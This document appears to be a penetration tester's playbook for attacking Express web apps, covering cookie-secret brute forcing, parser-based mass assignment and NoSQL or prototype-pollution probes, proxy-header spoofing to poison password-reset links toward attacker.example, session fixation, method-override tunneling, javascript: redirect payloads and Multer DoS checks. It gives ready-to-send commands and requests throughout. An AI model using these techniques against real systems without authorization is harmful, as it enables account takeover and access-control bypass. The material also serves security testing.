# Node.js Express Field Playbook

## Express Fingerprinting

**When to use:** Target returns unknown framework headers or verbose errors; need to confirm Express before choosing parser/session/proxy attack paths.

| Indicator | Where to look | Notes |
|---|---|---|
| `X-Powered-By: Express` | Response headers | Stripped by many frameworks/deployments; absence proves nothing |
| Stack traces | 500 error body | `express`, `body-parser`, `qs`, `cookie-parser`, `express-session`, `finalhandler` |
| Signed cookies | `Set-Cookie` | Prefix `s:` = signed cookie (cookie-parser / express-session) |
| JSON cookies | `Set-Cookie` | Prefix `j:` = JSON cookie, auto-parsed by cookie-parser |
| Session cookie name | `Set-Cookie` | `connect.sid` (express-session) or custom name |
| Method override | Request/query/body | `_method=PUT`, `_method=DELETE`, `X-HTTP-Method-Override` header |

**Actions**
1. Fetch root and a guaranteed-404 path, capture headers and body.
2. Grep responses for the tokens above.
3. Confirm the routing stack shape before attacking: Express core bugs are rare; the middleware chain (parsers, proxy trust, session, method tunneling) is the target.

```bash
curl -sk -i https://target.example/does-not-exist-zzz
```

---

## Cookie Secret Guessing and Re-signing

**When to use:** Signed cookie `s:...` or `j:...` present and you want to forge session state, impersonate a role, or validate a suspected weak secret.

**Preconditions:** `cookie-monster` installed; target issues a signed cookie; candidate secret wordlist (e.g. rockyou-derived list).

**Actions**
1. Capture the raw cookie value (strip the `s:` prefix and the trailing `.signature`).
2. Run single-cookie brute force against a known cookie name.
3. Run batch mode over many cookies at once.
4. On success, re-sign a crafted payload with the recovered secret and replay it.

```bash
cookie-monster -c eyJmb28iOiJiYXIifQ== -s LVMVxSNPdU_G8S3mkjlShUD78s4 -n session
```

```bash
cookie-monster -c eyJmb28iOiJiYXIifQ== -s LVMVxSNPdU_G8S3mkjlShUD78s4 -w custom.lst
```

```bash
cookie-monster -b -f cookies.json
```

```bash
cookie-monster -b -f cookies.json -w custom.lst
```

```bash
cookie-monster -e -f new_cookie.json -k secret
```

**Behavioral notes**
- An invalid signature on a signed cookie yields value `false`, not the attacker string — a wrong secret produces an obviously broken session, not a subtle one.
- `cookie-parser` verifies an array of secrets in order; retained rotation keys keep old signatures valid. Recovering one old key may still be enough.

---

## Query String and URL-Encoded Parser Abuse

**When to use:** Parsed keys appear to become objects (arrays/objects in responses, mass-assigned fields, NoSQL errors).

**Preconditions / version gates**
- `req.query` parser is app-configured: `app.set('query parser', 'extended')` (qs) or `'simple'`.
- Express 5 changed the **default query parser to `simple`**: `?user[role]=admin` stays a literal key unless the app restores `extended`. Verify by observing whether nested syntax is honored.
- `express.urlencoded({ extended: true })` is unaffected by the Express 5 change — nested keys still parse in form bodies.
- Vulnerability requires the parsed object to reach a sink: `Object.assign`/spread merge, `_.merge`, `_.set`, DB write, template render.

**Actions**
1. Probe mass-assignment style on the target's real parameter names.
2. Probe nested/`qs` syntax.
3. Probe the same nesting against a `urlencoded` body endpoint.
4. Confirm the server's interpretation from the response body, error text, or persisted state.
5. Escalate on confirmation: mass assignment (CWE-915), prototype pollution gadgets, NoSQL operator injection.

```bash
# Mass assignment style probe
curl 'https://target.example/profile?role=admin&isAdmin=true'
```

```bash
# Nested object / qs syntax
curl 'https://target.example/search?user[role]=admin&filters[name][$ne]=x'
```

```bash
# URL-encoded body against express.urlencoded({ extended: true })
curl -X POST 'https://target.example/api/update' -H 'Content-Type: application/x-www-form-urlencoded' --data 'profile[role]=admin&filters[$ne]=x'
```

**Extra parser tests to send**

| Test | Purpose |
|---|---|
| Deep nesting (`a[b][c][d]...` many levels) | Parser depth limits, timeouts, 400/413 behavior differences |
| Duplicate keys (`x=1&x=2`) | First-wins vs last-wins vs array coercion |
| Bracket syntax `a[b][c]=1` vs dotted `a.b=1` | Which parser shape is active |
| `__proto__[x]=y`, `constructor[prototype][x]=y` | Prototype pollution entry points |
| `a[b]=1&a[c]=2` mixed types | Type-confusion in `qs` vs `simple` |

---

## `trust proxy` Abuse

**When to use:** App sets `app.set('trust proxy', true)` or a hop count; you want to spoof client identity or host/proto.

**Preconditions:** Reverse proxy must pass client-supplied forwarding headers through without overwriting them. Verify: send a test header and observe `req.ip`, `req.hostname`, generated URLs, or `Set-Cookie` flags.

**Affected values**
- `req.hostname` ← `X-Forwarded-Host`
- `req.protocol` ← `X-Forwarded-Proto`
- `req.ip` / `req.ips` ← `X-Forwarded-For`

**Actions**
1. Send the spoofing request with a password-reset / email-triggering route.
2. Compare the generated link, `Location` header, logs, and access-control decision against the spoofed values.
3. Test the IP-based control: repeat with a trusted source IP such as `127.0.0.1`.

```http
POST /reset-password HTTP/1.1
Host: target.example
X-Forwarded-Host: attacker.example
X-Forwarded-Proto: https
X-Forwarded-For: 127.0.0.1
Content-Type: application/json

{"email":"victim@target.example"}
```

**Impact checklist**
- Password-reset / absolute-URL poisoning
- IP allowlist, rate-limit, or audit-trail bypass
- Secure-cookie / HTTPS-only logic keyed on `req.protocol`
- Cache poisoning or cache deception via absolute links built from forwarded host/proto

---

## express-session Testing

**When to use:** Target issues a session cookie (`connect.sid` or custom); need to test fixation, secret reuse, or session lifecycle.

**Preconditions:** Access to a login form and the ability to observe the SID value before and after authentication.

**Actions**
1. Obtain an anonymous session cookie from the target.
2. Authenticate using that cookie (or hand it to a victim).
3. Compare the SID before and after login. If unchanged, state is bound to a pre-auth SID → fixation.
4. Replay the same cookie from a separate browser/session to confirm the authenticated state follows it.
5. Check for rotation in source/behavior: `req.session.regenerate()` is the middleware's built-in rotation primitive; its absence after privilege change confirms the gap.
6. Verify the secret array: if an old key still validates, rotation is incomplete.

**Configuration notes**
- `saveUninitialized: true` stores new unmodified sessions. It does not create fixation on its own, but it hands out pre-authentication SIDs, which makes a missing rotate step directly testable.
- `MemoryStore` is not production-grade: leaks memory under load, does not scale past one process, loses sessions on restart. Low impact for an attacker; useful as a finding.

**Fixation workflow**

| Step | Action |
|---|---|
| 1 | Fetch an anonymous session cookie |
| 2 | Send it to a victim, or authenticate with it yourself |
| 3 | Check whether login binds auth state to the existing SID |
| 4 | Replay the cookie in a clean session |
| 5 | Confirm impact with a privileged action |

---

## Method Override Tunneling

**When to use:** Route accepts only POST at the edge (WAF, CSRF check, front-end), but the app registers PUT/PATCH/DELETE handlers.

**Preconditions:** `method-override` middleware enabled. Default config checks only original POST requests (`options.methods: ['POST']`) — send POST always.

**Actions**
1. Send POST with the override in the header.
2. Send POST with the override in the query string.
3. Send POST with the override in the body.
4. Compare the response and side effects against the same verb sent directly (blocked at the edge).
5. Confirm the effect server-side, not just by status code.

```http
POST /users/42 HTTP/1.1
Host: target.example
X-HTTP-Method-Override: DELETE
Content-Type: application/x-www-form-urlencoded

confirm=yes
```

```http
POST /users/42?_method=PUT HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded

role=admin
```

**Impact**
- Reaching hidden PUT/PATCH/DELETE routes behind a POST-only edge control
- Bypassing route-specific middleware that validates `req.method` only
- CSRF against state-changing handlers where only the outer method is validated

**Pivot:** if user input reaches `eval`, `new Function`, or `vm`, test server-side JavaScript injection.

---

## Redirect Helper URL Handling

**When to use:** App passes user-controlled URLs to `res.location()` / `res.redirect()`, or renders absolute links from user input.

**Version gates**
- Express 4 **before 4.19.2** and Express 5 prereleases **before beta.3**: `res.location()` encoded malformed URLs *after* application allowlist checks — the changed interpretation can bypass an otherwise correct allowlist.
- Older `res.redirect()` responses embedded the target in an HTML `<a href="...">`. HTML escaping did not neutralize a `javascript:` scheme, but execution required the victim to click the link before the redirect completed — reflection alone is not proof of XSS; verify click-through.
- Older `serve-static` directory redirects used the same response-template pattern; exploitable only with attacker control of the URL reaching that middleware.

**Actions**
1. Send a `javascript:` scheme through the redirect parameter.
2. Compare the app's validated value against the emitted `Location` header and against the body.
3. Check the response `Content-Type` and body for a rendered `<a href>`.
4. Repeat with a malformed-but-allowlisted-looking URL (encoding tricks) if the version is pre-4.19.2.

```bash
curl -i --path-as-is 'https://target.example/login?next=javascript:alert(1)'
```

---

## Multer Multipart Parser Checks

**When to use:** Express upload route using Multer; need to check parser resource behavior and file-size limit enforcement.

**Preconditions:** Multer **before 2.3.0** for both issues. Do not send the process-blocking index to a live service.

**Actions**
1. Confirm route acceptance with small indices: `items[0]` and `items[name]` on the same base.
2. Confirm the installed version from source/lockfile instead of triggering the DoS.
3. For the size-limit case, compare a normal oversized upload against one whose `fileFilter` decision is slow and asynchronous.
4. Verify whether the oversized file persisted or was processed — a 200 status is not sufficient evidence.
5. Run the version inventory across the deployment.

**Issue 1 — sparse array index DoS (Multer < 2.3.0)**
A large numeric bracket index followed by a nonnumeric key on the same base converts a sparse array into an object by iterating its full length, blocking the event loop.

**Issue 2 — async `fileFilter` size-limit bypass (Multer < 2.3.0)**
The file stream can exceed `limits.fileSize` before the filter callback installs the limit listener, so the upload is accepted. Requires an asynchronous filter and an otherwise valid upload.

```bash
npm ls express multer append-field serve-static
```

---

## Pre-Engagement Version Inventory

**When to use:** You have source, a lockfile, or a package.json for the target; want to place every check above on the correct side of its version gate.

**Actions**
1. List the framework and upload/parser dependency versions.
2. Cross-reference the gate table below before spending time on a given technique.
3. Record `express`, `cookie-parser`, `express-session`, `method-override`, `multer`, `qs`, `body-parser`, `append-field`, `serve-static`.

| Technique | Version gate |
|---|---|
| Malformed-URL redirect allowlist bypass | Express 4 < 4.19.2; Express 5 prerelease < beta.3 |
| Nested query parsing | Express 5 defaults to `simple`; needs app override to `extended` |
| Nested form-body parsing | `express.urlencoded({ extended: true })` — any Express 4/5 |
| Multer sparse-index DoS | Multer < 2.3.0 |
| Multer async `fileFilter` size bypass | Multer < 2.3.0 |
| Cookie secret rotation weakness | `cookie-parser` / `express-session` configured with a secret array |
